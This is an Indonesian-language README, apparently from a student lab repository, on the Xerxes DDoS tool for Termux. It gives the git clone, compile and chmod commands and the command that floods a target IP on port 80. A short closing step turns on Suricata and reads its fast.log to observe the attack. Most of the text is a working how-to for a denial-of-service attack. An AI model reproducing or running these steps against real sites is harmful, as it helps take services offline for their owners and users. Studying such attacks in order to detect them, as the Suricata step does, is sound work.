## Pengertian Xerxes
Xerxes adalah tool Termux yang berfungsi untuk menyerang website atau yang biasa di sebut DDOS Attack, keunggulan tool ini adalah cara penggunaannya yang sangat mudah dan juga cepat dalam pengoprasiannya.
## Cara Installasi Xerxes
`apt update && apt upgrade`

`apt install git`

`pkg install clang`

`git clone https://github.com/zanyarjamal/xerxes`
## Cara Penyerangan
Pertama, compile file tersebut sehingga terbentu sebuah file baru. Dengan perintah :

`gcc -o xerxes xerxes.c`

Selanjutnya, untuk permissionnya ketikan perintah dibawah ini :

`chmod 777 xerxes`

Berikut hasil gambar di Kali Linux nya :

![](https://github.com/Meilanilani/DDOS_Attack/blob/master/compile%20xerxes%20dan%20memberi%20permission.JPG)

Lalu, aktifkan Suricata :

![](https://github.com/Meilanilani/DDOS_Attack/blob/master/aktv%20suricata.JPG)

Kemudian masukkan IP tujuan yang akan diserang dengan perintah berikut :

`/xerxes IP 80`

Hasil penyerangannya, seperti berikut :

![](https://github.com/Meilanilani/DDOS_Attack/blob/master/penyerangan.JPG)

Dan periksa log di Suricata dengan perintah berikut :

`tail -f /var/log/suricata/fast.log`

![](https://github.com/Meilanilani/DDOS_Attack/blob/master/log.JPG)